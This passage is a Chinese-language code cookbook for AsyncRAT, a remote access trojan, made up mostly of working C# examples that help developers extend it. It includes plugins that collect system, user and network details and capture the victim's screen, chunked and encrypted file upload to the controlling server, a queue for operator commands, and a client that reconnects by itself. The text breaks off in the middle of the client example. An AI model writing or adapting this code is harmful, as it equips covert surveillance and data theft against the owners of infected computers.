# AsyncRAT C# - 代码示例集合

本文档提供了 AsyncRAT 的各种实用代码示例，帮助您快速实现常见功能。

## 目录
1. [基础通信示例](#基础通信示例)
2. [文件传输示例](#文件传输示例)
3. [加密解密示例](#加密解密示例)
4. [插件开发示例](#插件开发示例)
5. [高级应用示例](#高级应用示例)

---

## 基础通信示例

### 示例 1: 简单的 Ping-Pong

#### 客户端代码
```csharp
using Client.Connection;
using MessagePackLib.MessagePack;
using System;

public class PingPongClient
{
    public static void SendPing()
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "ping";
        msgpack.ForcePathObject("Timestamp").AsInteger = DateTimeOffset.Now.ToUnixTimeSeconds();
        
        ClientSocket.Send(msgpack.Encode2Bytes());
        Console.WriteLine("发送 Ping");
    }
    
    public static void HandlePong(MsgPack msgpack)
    {
        long timestamp = msgpack.ForcePathObject("Timestamp").AsInteger;
        long currentTime = DateTimeOffset.Now.ToUnixTimeSeconds();
        long latency = currentTime - timestamp;
        
        Console.WriteLine($"收到 Pong，延迟: {latency} 秒");
    }
}
```

#### 服务器代码
```csharp
using MessagePackLib.MessagePack;
using System;

public class PingPongServer
{
    public static void HandlePing(MsgPack msgpack, Client client)
    {
        long timestamp = msgpack.ForcePathObject("Timestamp").AsInteger;
        
        // 发送 Pong 响应
        MsgPack response = new MsgPack();
        response.ForcePathObject("Packet").AsString = "pong";
        response.ForcePathObject("Timestamp").AsInteger = timestamp;
        
        client.Send(response.Encode2Bytes());
        Console.WriteLine($"向客户端 {client.ID} 发送 Pong");
    }
}
```

---

### 示例 2: 发送和接收文本消息

#### 发送消息
```csharp
using MessagePackLib.MessagePack;

public class MessageSender
{
    public static void SendMessage(string message, string recipient = "all")
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "Message";
        msgpack.ForcePathObject("Content").AsString = message;
        msgpack.ForcePathObject("Recipient").AsString = recipient;
        msgpack.ForcePathObject("Sender").AsString = Settings.Hwid;
        msgpack.ForcePathObject("Timestamp").AsInteger = DateTimeOffset.Now.ToUnixTimeSeconds();
        
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
}

// 使用示例
MessageSender.SendMessage("Hello, Server!", "server");
```

#### 接收消息
```csharp
public class MessageReceiver
{
    public static void HandleMessage(MsgPack msgpack)
    {
        string content = msgpack.ForcePathObject("Content").AsString;
        string sender = msgpack.ForcePathObject("Sender").AsString;
        long timestamp = msgpack.ForcePathObject("Timestamp").AsInteger;
        
        DateTime time = DateTimeOffset.FromUnixTimeSeconds(timestamp).LocalDateTime;
        Console.WriteLine($"[{time}] {sender}: {content}");
    }
}
```

---

### 示例 3: 发送结构化数据

```csharp
using MessagePackLib.MessagePack;
using System;

public class StructuredDataExample
{
    public class UserInfo
    {
        public string Username { get; set; }
        public int Age { get; set; }
        public string Email { get; set; }
        public string[] Roles { get; set; }
    }
    
    // 序列化对象
    public static byte[] SerializeUserInfo(UserInfo user)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "UserInfo";
        msgpack.ForcePathObject("User/Username").AsString = user.Username;
        msgpack.ForcePathObject("User/Age").AsInteger = user.Age;
        msgpack.ForcePathObject("User/Email").AsString = user.Email;
        
        // 添加数组
        MsgPack rolesArray = new MsgPack();
        foreach (string role in user.Roles)
        {
            rolesArray.AsArray.Add(role);
        }
        msgpack.ForcePathObject("User/Roles").SetAsBytes(rolesArray.Encode2Bytes());
        
        return msgpack.Encode2Bytes();
    }
    
    // 反序列化对象
    public static UserInfo DeserializeUserInfo(byte[] data)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.DecodeFromBytes(data);
        
        UserInfo user = new UserInfo
        {
            Username = msgpack.ForcePathObject("User/Username").AsString,
            Age = (int)msgpack.ForcePathObject("User/Age").AsInteger,
            Email = msgpack.ForcePathObject("User/Email").AsString
        };
        
        // 解析数组
        MsgPack rolesData = new MsgPack();
        rolesData.DecodeFromBytes(msgpack.ForcePathObject("User/Roles").GetAsBytes());
        
        user.Roles = new string[rolesData.AsArray.Length];
        for (int i = 0; i < rolesData.AsArray.Length; i++)
        {
            user.Roles[i] = rolesData.AsArray[i].AsString;
        }
        
        return user;
    }
}

// 使用示例
UserInfo user = new UserInfo
{
    Username = "alice",
    Age = 25,
    Email = "alice@example.com",
    Roles = new[] { "Admin", "User" }
};

byte[] serialized = StructuredDataExample.SerializeUserInfo(user);
UserInfo deserialized = StructuredDataExample.DeserializeUserInfo(serialized);
```

---

## 文件传输示例

### 示例 4: 分块传输大文件

```csharp
using System;
using System.IO;
using System.Security.Cryptography;
using MessagePackLib.MessagePack;

public class FileTransferManager
{
    private const int CHUNK_SIZE = 64 * 1024; // 64 KB per chunk
    
    // 发送文件（分块）
    public static void SendLargeFile(string filePath)
    {
        if (!File.Exists(filePath))
        {
            Console.WriteLine("文件不存在");
            return;
        }
        
        FileInfo fileInfo = new FileInfo(filePath);
        string fileId = Guid.NewGuid().ToString();
        string fileHash = CalculateFileHash(filePath);
        
        // 发送文件元数据
        SendFileMetadata(fileId, fileInfo.Name, fileInfo.Length, fileHash);
        
        // 分块发送文件内容
        using (FileStream fs = new FileStream(filePath, FileMode.Open, FileAccess.Read))
        {
            byte[] buffer = new byte[CHUNK_SIZE];
            int chunkIndex = 0;
            int bytesRead;
            
            while ((bytesRead = fs.Read(buffer, 0, buffer.Length)) > 0)
            {
                byte[] chunk = new byte[bytesRead];
                Array.Copy(buffer, chunk, bytesRead);
                
                SendFileChunk(fileId, chunkIndex, chunk, bytesRead == buffer.Length);
                chunkIndex++;
                
                // 显示进度
                double progress = (double)fs.Position / fs.Length * 100;
                Console.Write($"\r发送进度: {progress:F2}%");
            }
        }
        
        Console.WriteLine("\n文件发送完成");
        SendFileComplete(fileId);
    }
    
    private static void SendFileMetadata(string fileId, string fileName, long fileSize, string fileHash)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "FileMetadata";
        msgpack.ForcePathObject("FileId").AsString = fileId;
        msgpack.ForcePathObject("FileName").AsString = fileName;
        msgpack.ForcePathObject("FileSize").AsInteger = fileSize;
        msgpack.ForcePathObject("FileHash").AsString = fileHash;
        msgpack.ForcePathObject("ChunkSize").AsInteger = CHUNK_SIZE;
        
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
    
    private static void SendFileChunk(string fileId, int chunkIndex, byte[] data, bool hasMore)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "FileChunk";
        msgpack.ForcePathObject("FileId").AsString = fileId;
        msgpack.ForcePathObject("ChunkIndex").AsInteger = chunkIndex;
        msgpack.ForcePathObject("Data").SetAsBytes(data);
        msgpack.ForcePathObject("HasMore").SetAsBoolean(hasMore);
        
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
    
    private static void SendFileComplete(string fileId)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "FileComplete";
        msgpack.ForcePathObject("FileId").AsString = fileId;
        
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
    
    private static string CalculateFileHash(string filePath)
    {
        using (var sha256 = SHA256.Create())
        using (var stream = File.OpenRead(filePath))
        {
            byte[] hash = sha256.ComputeHash(stream);
            return BitConverter.ToString(hash).Replace("-", "").ToLowerInvariant();
        }
    }
}
```

#### 接收文件（服务器端）

```csharp
using System.Collections.Generic;
using System.IO;

public class FileReceiver
{
    private class FileTransferSession
    {
        public string FileId { get; set; }
        public string FileName { get; set; }
        public long FileSize { get; set; }
        public string FileHash { get; set; }
        public List<byte[]> Chunks { get; set; } = new List<byte[]>();
        public long ReceivedBytes { get; set; }
    }
    
    private static Dictionary<string, FileTransferSession> activeTransfers = 
        new Dictionary<string, FileTransferSession>();
    
    public static void HandleFileMetadata(MsgPack msgpack)
    {
        string fileId = msgpack.ForcePathObject("FileId").AsString;
        string fileName = msgpack.ForcePathObject("FileName").AsString;
        long fileSize = msgpack.ForcePathObject("FileSize").AsInteger;
        string fileHash = msgpack.ForcePathObject("FileHash").AsString;
        
        var session = new FileTransferSession
        {
            FileId = fileId,
            FileName = fileName,
            FileSize = fileSize,
            FileHash = fileHash
        };
        
        activeTransfers[fileId] = session;
        Console.WriteLine($"开始接收文件: {fileName} ({fileSize} 字节)");
    }
    
    public static void HandleFileChunk(MsgPack msgpack)
    {
        string fileId = msgpack.ForcePathObject("FileId").AsString;
        int chunkIndex = (int)msgpack.ForcePathObject("ChunkIndex").AsInteger;
        byte[] data = msgpack.ForcePathObject("Data").GetAsBytes();
        
        if (!activeTransfers.ContainsKey(fileId))
        {
            Console.WriteLine("未找到文件传输会话");
            return;
        }
        
        var session = activeTransfers[fileId];
        session.Chunks.Add(data);
        session.ReceivedBytes += data.Length;
        
        double progress = (double)session.ReceivedBytes / session.FileSize * 100;
        Console.Write($"\r接收进度: {progress:F2}%");
    }
    
    public static void HandleFileComplete(MsgPack msgpack)
    {
        string fileId = msgpack.ForcePathObject("FileId").AsString;
        
        if (!activeTransfers.ContainsKey(fileId))
        {
            Console.WriteLine("未找到文件传输会话");
            return;
        }
        
        var session = activeTransfers[fileId];
        
        // 合并所有分块
        string savePath = Path.Combine(Application.StartupPath, "Downloads", session.FileName);
        Directory.CreateDirectory(Path.GetDirectoryName(savePath));
        
        using (FileStream fs = new FileStream(savePath, FileMode.Create))
        {
            foreach (byte[] chunk in session.Chunks)
            {
                fs.Write(chunk, 0, chunk.Length);
            }
        }
        
        // 验证文件哈希
        string receivedHash = CalculateFileHash(savePath);
        if (receivedHash == session.FileHash)
        {
            Console.WriteLine($"\n文件接收成功: {session.FileName}");
        }
        else
        {
            Console.WriteLine($"\n文件损坏，哈希不匹配");
            File.Delete(savePath);
        }
        
        activeTransfers.Remove(fileId);
    }
    
    private static string CalculateFileHash(string filePath)
    {
        using (var sha256 = System.Security.Cryptography.SHA256.Create())
        using (var stream = File.OpenRead(filePath))
        {
            byte[] hash = sha256.ComputeHash(stream);
            return BitConverter.ToString(hash).Replace("-", "").ToLowerInvariant();
        }
    }
}
```

---

## 加密解密示例

### 示例 5: 端到端加密通信

```csharp
using Client.Algorithm;
using MessagePackLib.MessagePack;
using System;
using System.Text;

public class SecureCommunication
{
    private static Aes256 aes;
    
    // 初始化加密
    public static void Initialize(string sharedKey)
    {
        aes = new Aes256(sharedKey);
        Console.WriteLine("加密通信已初始化");
    }
    
    // 发送加密消息
    public static void SendEncryptedMessage(string message)
    {
        // 加密消息
        string encrypted = aes.Encrypt(message);
        
        // 创建数据包
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "EncryptedMessage";
        msgpack.ForcePathObject("Data").AsString = encrypted;
        msgpack.ForcePathObject("Timestamp").AsInteger = DateTimeOffset.Now.ToUnixTimeSeconds();
        
        ClientSocket.Send(msgpack.Encode2Bytes());
        Console.WriteLine("已发送加密消息");
    }
    
    // 接收加密消息
    public static string ReceiveEncryptedMessage(MsgPack msgpack)
    {
        try
        {
            string encrypted = msgpack.ForcePathObject("Data").AsString;
            string decrypted = aes.Decrypt(encrypted);
            
            Console.WriteLine($"接收到消息: {decrypted}");
            return decrypted;
        }
        catch (Exception ex)
        {
            Console.WriteLine($"解密失败: {ex.Message}");
            return null;
        }
    }
    
    // 发送加密文件
    public static void SendEncryptedFile(string filePath)
    {
        byte[] fileData = System.IO.File.ReadAllBytes(filePath);
        byte[] encrypted = aes.Encrypt(fileData);
        
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "EncryptedFile";
        msgpack.ForcePathObject("FileName").AsString = System.IO.Path.GetFileName(filePath);
        msgpack.ForcePathObject("Data").SetAsBytes(encrypted);
        
        ClientSocket.Send(msgpack.Encode2Bytes());
        Console.WriteLine($"已发送加密文件: {filePath}");
    }
    
    // 接收加密文件
    public static void ReceiveEncryptedFile(MsgPack msgpack, string savePath)
    {
        try
        {
            string fileName = msgpack.ForcePathObject("FileName").AsString;
            byte[] encryptedData = msgpack.ForcePathObject("Data").GetAsBytes();
            
            byte[] decrypted = aes.Decrypt(encryptedData);
            
            string fullPath = System.IO.Path.Combine(savePath, fileName);
            System.IO.File.WriteAllBytes(fullPath, decrypted);
            
            Console.WriteLine($"已保存解密文件: {fullPath}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"文件解密失败: {ex.Message}");
        }
    }
}

// 使用示例
SecureCommunication.Initialize("MySharedSecretKey123");
SecureCommunication.SendEncryptedMessage("This is a secret message");
SecureCommunication.SendEncryptedFile("confidential.pdf");
```

---

## 插件开发示例

### 示例 6: 系统信息收集插件

```csharp
using System;
using System.Management;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using MessagePackLib.MessagePack;
using System.Net.Security;

namespace Plugin
{
    public class Plugin
    {
        private Socket socket;
        private SslStream sslStream;
        
        public void Run(
            Socket tcpSocket,
            X509Certificate2 certificate,
            string hwid,
            byte[] msgpackBytes,
            string currentApp,
            string mutex,
            string bdos,
            string install)
        {
            this.socket = tcpSocket;
            this.sslStream = new SslStream(new NetworkStream(socket, false));
            
            try
            {
                // 收集系统信息
                MsgPack response = new MsgPack();
                response.ForcePathObject("Packet").AsString = "SystemInfo";
                response.ForcePathObject("HWID").AsString = hwid;
                
                // 操作系统信息
                response.ForcePathObject("OS/Name").AsString = GetOSName();
                response.ForcePathObject("OS/Version").AsString = Environment.OSVersion.Version.ToString();
                response.ForcePathObject("OS/Architecture").AsString = Environment.Is64BitOperatingSystem ? "x64" : "x86";
                
                // 硬件信息
                response.ForcePathObject("Hardware/CPU").AsString = GetCPUInfo();
                response.ForcePathObject("Hardware/RAM").AsString = GetRAMInfo();
                response.ForcePathObject("Hardware/Disk").AsString = GetDiskInfo();
                
                // 用户信息
                response.ForcePathObject("User/Name").AsString = Environment.UserName;
                response.ForcePathObject("User/Domain").AsString = Environment.UserDomainName;
                response.ForcePathObject("User/MachineName").AsString = Environment.MachineName;
                
                // 网络信息
                response.ForcePathObject("Network/IP").AsString = GetLocalIP();
                
                Send(response.Encode2Bytes());
                SendComplete();
            }
            catch (Exception ex)
            {
                SendError(ex.Message);
            }
        }
        
        private string GetOSName()
        {
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher("SELECT Caption FROM Win32_OperatingSystem"))
                {
                    foreach (ManagementObject os in searcher.Get())
                    {
                        return os["Caption"].ToString();
                    }
                }
            }
            catch { }
            return "Unknown";
        }
        
        private string GetCPUInfo()
        {
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher("SELECT Name FROM Win32_Processor"))
                {
                    foreach (ManagementObject cpu in searcher.Get())
                    {
                        return cpu["Name"].ToString();
                    }
                }
            }
            catch { }
            return "Unknown";
        }
        
        private string GetRAMInfo()
        {
            try
            {
                long totalRAM = 0;
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher("SELECT Capacity FROM Win32_PhysicalMemory"))
                {
                    foreach (ManagementObject ram in searcher.Get())
                    {
                        totalRAM += Convert.ToInt64(ram["Capacity"]);
                    }
                }
                return $"{totalRAM / (1024 * 1024 * 1024)} GB";
            }
            catch { }
            return "Unknown";
        }
        
        private string GetDiskInfo()
        {
            try
            {
                long totalSize = 0;
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher("SELECT Size FROM Win32_LogicalDisk WHERE DriveType=3"))
                {
                    foreach (ManagementObject disk in searcher.Get())
                    {
                        totalSize += Convert.ToInt64(disk["Size"]);
                    }
                }
                return $"{totalSize / (1024 * 1024 * 1024)} GB";
            }
            catch { }
            return "Unknown";
        }
        
        private string GetLocalIP()
        {
            try
            {
                return System.Net.Dns.GetHostEntry(System.Net.Dns.GetHostName())
                    .AddressList.FirstOrDefault(ip => ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                    ?.ToString() ?? "Unknown";
            }
            catch { }
            return "Unknown";
        }
        
        private void SendComplete()
        {
            MsgPack msgpack = new MsgPack();
            msgpack.ForcePathObject("Packet").AsString = "Received";
            Send(msgpack.Encode2Bytes());
        }
        
        private void SendError(string error)
        {
            MsgPack msgpack = new MsgPack();
            msgpack.ForcePathObject("Packet").AsString = "Error";
            msgpack.ForcePathObject("Error").AsString = error;
            Send(msgpack.Encode2Bytes());
        }
        
        private void Send(byte[] data)
        {
            byte[] buffersize = BitConverter.GetBytes(data.Length);
            socket.Poll(-1, SelectMode.SelectWrite);
            sslStream.Write(buffersize, 0, buffersize.Length);
            sslStream.Write(data, 0, data.Length);
            sslStream.Flush();
        }
    }
}
```

---

### 示例 7: 屏幕截图插件

```csharp
using System;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using MessagePackLib.MessagePack;

namespace Plugin
{
    public class Plugin
    {
        private Socket socket;
        
        public void Run(
            Socket tcpSocket,
            X509Certificate2 certificate,
            string hwid,
            byte[] msgpackBytes,
            string currentApp,
            string mutex,
            string bdos,
            string install)
        {
            this.socket = tcpSocket;
            
            try
            {
                // 解析参数
                MsgPack parameters = new MsgPack();
                parameters.DecodeFromBytes(msgpackBytes);
                
                int quality = 75; // 默认质量
                if (parameters.FindObject("Quality") != null)
                {
                    quality = (int)parameters.ForcePathObject("Quality").AsInteger;
                }
                
                // 截取屏幕
                byte[] screenshot = CaptureScreen(quality);
                
                // 发送截图
                MsgPack response = new MsgPack();
                response.ForcePathObject("Packet").AsString = "Screenshot";
                response.ForcePathObject("HWID").AsString = hwid;
                response.ForcePathObject("Image").SetAsBytes(screenshot);
                response.ForcePathObject("Timestamp").AsInteger = DateTimeOffset.Now.ToUnixTimeSeconds();
                
                Send(response.Encode2Bytes());
                SendComplete();
            }
            catch (Exception ex)
            {
                SendError(ex.Message);
            }
        }
        
        private byte[] CaptureScreen(int quality)
        {
            // 获取屏幕尺寸
            int screenWidth = Screen.PrimaryScreen.Bounds.Width;
            int screenHeight = Screen.PrimaryScreen.Bounds.Height;
            
            // 创建位图
            using (Bitmap bitmap = new Bitmap(screenWidth, screenHeight))
            {
                // 截图
                using (Graphics g = Graphics.FromImage(bitmap))
                {
                    g.CopyFromScreen(0, 0, 0, 0, bitmap.Size);
                }
                
                // 转换为字节数组
                using (MemoryStream ms = new MemoryStream())
                {
                    // 使用 JPEG 格式压缩
                    ImageCodecInfo jpegCodec = GetEncoder(ImageFormat.Jpeg);
                    EncoderParameters encoderParams = new EncoderParameters(1);
                    encoderParams.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, quality);
                    
                    bitmap.Save(ms, jpegCodec, encoderParams);
                    return ms.ToArray();
                }
            }
        }
        
        private ImageCodecInfo GetEncoder(ImageFormat format)
        {
            ImageCodecInfo[] codecs = ImageCodecInfo.GetImageDecoders();
            foreach (ImageCodecInfo codec in codecs)
            {
                if (codec.FormatID == format.Guid)
                {
                    return codec;
                }
            }
            return null;
        }
        
        private void SendComplete()
        {
            MsgPack msgpack = new MsgPack();
            msgpack.ForcePathObject("Packet").AsString = "Received";
            Send(msgpack.Encode2Bytes());
        }
        
        private void SendError(string error)
        {
            MsgPack msgpack = new MsgPack();
            msgpack.ForcePathObject("Packet").AsString = "Error";
            msgpack.ForcePathObject("Error").AsString = error;
            Send(msgpack.Encode2Bytes());
        }
        
        private void Send(byte[] data)
        {
            byte[] buffersize = BitConverter.GetBytes(data.Length);
            socket.Poll(-1, SelectMode.SelectWrite);
            socket.Send(buffersize);
            socket.Send(data);
        }
    }
}
```

---

## 高级应用示例

### 示例 8: 实时性能监控

```csharp
using System;
using System.Diagnostics;
using System.Threading;
using MessagePackLib.MessagePack;

public class PerformanceMonitor
{
    private static Timer monitorTimer;
    private static PerformanceCounter cpuCounter;
    private static PerformanceCounter ramCounter;
    
    public static void StartMonitoring(int intervalMs = 5000)
    {
        // 初始化性能计数器
        cpuCounter = new PerformanceCounter("Processor", "% Processor Time", "_Total");
        ramCounter = new PerformanceCounter("Memory", "Available MBytes");
        
        // 启动定时器
        monitorTimer = new Timer(CollectPerformanceData, null, 0, intervalMs);
        Console.WriteLine("性能监控已启动");
    }
    
    private static void CollectPerformanceData(object state)
    {
        try
        {
            float cpuUsage = cpuCounter.NextValue();
            float availableRAM = ramCounter.NextValue();
            
            // 获取进程信息
            Process currentProcess = Process.GetCurrentProcess();
            long processMemory = currentProcess.WorkingSet64 / (1024 * 1024); // MB
            
            // 创建性能报告
            MsgPack msgpack = new MsgPack();
            msgpack.ForcePathObject("Packet").AsString = "PerformanceData";
            msgpack.ForcePathObject("CPU").AsFloat = cpuUsage;
            msgpack.ForcePathObject("AvailableRAM").AsFloat = availableRAM;
            msgpack.ForcePathObject("ProcessMemory").AsInteger = processMemory;
            msgpack.ForcePathObject("Timestamp").AsInteger = DateTimeOffset.Now.ToUnixTimeSeconds();
            
            // 发送数据
            ClientSocket.Send(msgpack.Encode2Bytes());
            
            Console.WriteLine($"CPU: {cpuUsage:F2}%, RAM: {availableRAM:F2} MB, Process: {processMemory} MB");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"性能监控错误: {ex.Message}");
        }
    }
    
    public static void StopMonitoring()
    {
        monitorTimer?.Dispose();
        cpuCounter?.Dispose();
        ramCounter?.Dispose();
        Console.WriteLine("性能监控已停止");
    }
}

// 使用示例
PerformanceMonitor.StartMonitoring(5000); // 每5秒收集一次
```

---

### 示例 9: 命令队列系统

```csharp
using System;
using System.Collections.Generic;
using System.Threading;
using MessagePackLib.MessagePack;

public class CommandQueue
{
    private static Queue<Command> commandQueue = new Queue<Command>();
    private static object queueLock = new object();
    private static Thread processingThread;
    private static bool isRunning = false;
    
    public class Command
    {
        public string Type { get; set; }
        public MsgPack Parameters { get; set; }
        public DateTime QueuedAt { get; set; }
        public int Priority { get; set; }
    }
    
    // 启动命令处理器
    public static void Start()
    {
        if (isRunning) return;
        
        isRunning = true;
        processingThread = new Thread(ProcessCommands);
        processingThread.IsBackground = true;
        processingThread.Start();
        
        Console.WriteLine("命令队列已启动");
    }
    
    // 添加命令到队列
    public static void EnqueueCommand(string type, MsgPack parameters, int priority = 0)
    {
        Command cmd = new Command
        {
            Type = type,
            Parameters = parameters,
            QueuedAt = DateTime.Now,
            Priority = priority
        };
        
        lock (queueLock)
        {
            commandQueue.Enqueue(cmd);
            Console.WriteLine($"命令已加入队列: {type} (优先级: {priority})");
        }
    }
    
    // 处理命令
    private static void ProcessCommands()
    {
        while (isRunning)
        {
            Command cmd = null;
            
            lock (queueLock)
            {
                if (commandQueue.Count > 0)
                {
                    cmd = commandQueue.Dequeue();
                }
            }
            
            if (cmd != null)
            {
                try
                {
                    ExecuteCommand(cmd);
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"命令执行失败: {cmd.Type}, 错误: {ex.Message}");
                    Packet.Error($"命令执行失败: {cmd.Type} - {ex.Message}");
                }
            }
            else
            {
                Thread.Sleep(100); // 队列为空时等待
            }
        }
    }
    
    private static void ExecuteCommand(Command cmd)
    {
        Console.WriteLine($"执行命令: {cmd.Type}");
        
        switch (cmd.Type)
        {
            case "SendFile":
                string filePath = cmd.Parameters.ForcePathObject("FilePath").AsString;
                FileTransferManager.SendLargeFile(filePath);
                break;
                
            case "Screenshot":
                // 执行截图
                break;
                
            case "SystemInfo":
                // 收集系统信息
                break;
                
            default:
                Console.WriteLine($"未知命令类型: {cmd.Type}");
                break;
        }
    }
    
    // 停止命令处理器
    public static void Stop()
    {
        isRunning = false;
        processingThread?.Join(5000);
        Console.WriteLine("命令队列已停止");
    }
    
    // 获取队列状态
    public static int GetQueueSize()
    {
        lock (queueLock)
        {
            return commandQueue.Count;
        }
    }
}

// 使用示例
CommandQueue.Start();

MsgPack fileParams = new MsgPack();
fileParams.ForcePathObject("FilePath").AsString = @"C:\test.pdf";
CommandQueue.EnqueueCommand("SendFile", fileParams, priority: 1);
```

---

### 示例 10: 数据缓存系统

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using MessagePackLib.MessagePack;

public class DataCache
{
    private class CacheEntry
    {
        public string Key { get; set; }
        public byte[] Data { get; set; }
        public DateTime CreatedAt { get; set; }
        public DateTime ExpiresAt { get; set; }
        public int AccessCount { get; set; }
    }
    
    private static Dictionary<string, CacheEntry> cache = new Dictionary<string, CacheEntry>();
    private static object cacheLock = new object();
    private static Timer cleanupTimer;
    
    // 初始化缓存
    public static void Initialize(int cleanupIntervalMs = 60000)
    {
        cleanupTimer = new Timer(CleanupExpiredEntries, null, 0, cleanupIntervalMs);
        Console.WriteLine("数据缓存已初始化");
    }
    
    // 添加到缓存
    public static void Set(string key, byte[] data, int expirationSeconds = 300)
    {
        lock (cacheLock)
        {
            var entry = new CacheEntry
            {
                Key = key,
                Data = data,
                CreatedAt = DateTime.Now,
                ExpiresAt = DateTime.Now.AddSeconds(expirationSeconds),
                AccessCount = 0
            };
            
            cache[key] = entry;
            Console.WriteLine($"缓存已添加: {key} ({data.Length} 字节, 过期时间: {expirationSeconds}秒)");
        }
    }
    
    // 从缓存获取
    public static byte[] Get(string key)
    {
        lock (cacheLock)
        {
            if (cache.ContainsKey(key))
            {
                var entry = cache[key];
                
                // 检查是否过期
                if (DateTime.Now > entry.ExpiresAt)
                {
                    cache.Remove(key);
                    Console.WriteLine($"缓存已过期: {key}");
                    return null;
                }
                
                entry.AccessCount++;
                Console.WriteLine($"缓存命中: {key} (访问次数: {entry.AccessCount})");
                return entry.Data;
            }
            
            Console.WriteLine($"缓存未命中: {key}");
            return null;
        }
    }
    
    // 删除缓存项
    public static bool Remove(string key)
    {
        lock (cacheLock)
        {
            if (cache.Remove(key))
            {
                Console.WriteLine($"缓存已删除: {key}");
                return true;
            }
            return false;
        }
    }
    
    // 清理过期条目
    private static void CleanupExpiredEntries(object state)
    {
        lock (cacheLock)
        {
            var now = DateTime.Now;
            var expiredKeys = cache.Where(kvp => now > kvp.Value.ExpiresAt)
                                   .Select(kvp => kvp.Key)
                                   .ToList();
            
            foreach (var key in expiredKeys)
            {
                cache.Remove(key);
            }
            
            if (expiredKeys.Count > 0)
            {
                Console.WriteLine($"清理了 {expiredKeys.Count} 个过期缓存项");
            }
        }
    }
    
    // 获取缓存统计
    public static void PrintStatistics()
    {
        lock (cacheLock)
        {
            Console.WriteLine($"\n=== 缓存统计 ===");
            Console.WriteLine($"总条目数: {cache.Count}");
            
            long totalSize = cache.Sum(kvp => kvp.Value.Data.Length);
            Console.WriteLine($"总大小: {totalSize / 1024} KB");
            
            if (cache.Count > 0)
            {
                var mostAccessed = cache.OrderByDescending(kvp => kvp.Value.AccessCount).First();
                Console.WriteLine($"最常访问: {mostAccessed.Key} ({mostAccessed.Value.AccessCount} 次)");
            }
            
            Console.WriteLine($"==================\n");
        }
    }
}

// 使用示例
DataCache.Initialize();

// 缓存 MsgPack 数据
MsgPack data = new MsgPack();
data.ForcePathObject("User").AsString = "Alice";
byte[] encoded = data.Encode2Bytes();
DataCache.Set("user_alice", encoded, expirationSeconds: 300);

// 从缓存获取
byte[] cached = DataCache.Get("user_alice");
if (cached != null)
{
    MsgPack restored = new MsgPack();
    restored.DecodeFromBytes(cached);
    string userName = restored.ForcePathObject("User").AsString;
}

// 显示统计
DataCache.PrintStatistics();
```

---

## 综合示例

### 示例 11: 完整的客户端应用

```csharp
using System;
using System.Threading;
using Client;
using Client.Connection;
using Client.Handle_Packet;
using MessagePackLib.MessagePack;

class AsyncRATClient
{
    private static bool isRunning = true;
    
    static void Main(string[] args)
    {
        Console.WriteLine("AsyncRAT 客户端启动中...");
        
        // 初始化设置
        if (!Settings.InitializeSettings())
        {
            Console.WriteLine("设置初始化失败");
            return;
        }
        
        // 启动各个组件
        CommandQueue.Start();
        DataCache.Initialize();
        PerformanceMonitor.StartMonitoring(10000);
        
        // 连接到服务器
        ConnectToServer();
        
        // 处理用户输入
        Thread inputThread = new Thread(HandleUserInput);
        inputThread.Start();
        
        // 主循环
        while (isRunning)
        {
            if (!ClientSocket.IsConnected)
            {
                Console.WriteLine("连接断开，尝试重连...");
                Thread.Sleep(5000);
                ConnectToServer();
            }
            Thread.Sleep(1000);
        }
        
        // 清理
        Cleanup();
    }
    
    static void ConnectToServer()
    {
        try
        {
            ClientSocket.InitializeClient();
            if (ClientSocket.IsConnected)
            {
                Console.WriteLine("已连接到服务器");
                SendInitialInfo();
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"连接失败: {ex.Message}");
        }
    }
    
    static void SendInitialInfo()
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "ClientInfo";
        msgpack.ForcePathObject("HWID").AsString = Settings.Hwid;
        msgpack.ForcePathObject("Version").AsString = Settings.Version;
        msgpack.ForcePathObject("Group").AsString = Settings.Group;
        msgpack.ForcePathObject("OS").AsString = Environment.OSVersion.ToString();
        
        ClientSocket.Send(msgpack.Encode2Bytes());
    }
    
    static void HandleUserInput()
    {
        while (isRunning)
        {
            string input = Console.ReadLine();
            
            if (string.IsNullOrEmpty(input))
                continue;
                
            string[] parts = input.Split(' ');
            string command = parts[0].ToLower();
            
            switch (command)
            {
                case "send":
                    if (parts.Length > 1)
                    {
                        string message = string.Join(" ", parts, 1, parts.Length - 1);
                        SendMessage(message);
                    }
                    break;
                    
                case "file":
                    if (parts.Length > 1)
                    {
                        FileTransferManager.SendLargeFile(parts[1]);
                    }
                    break;
                    
                case "stats":
                    DataCache.PrintStatistics();
                    Console.WriteLine($"命令队列: {CommandQueue.GetQueueSize()} 个待处理");
                    break;
                    
                case "exit":
                    isRunning = false;
                    break;
                    
                default:
                    Console.WriteLine("未知命令");
                    break;
            }
        }
    }
    
    static void SendMessage(string message)
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "Message";
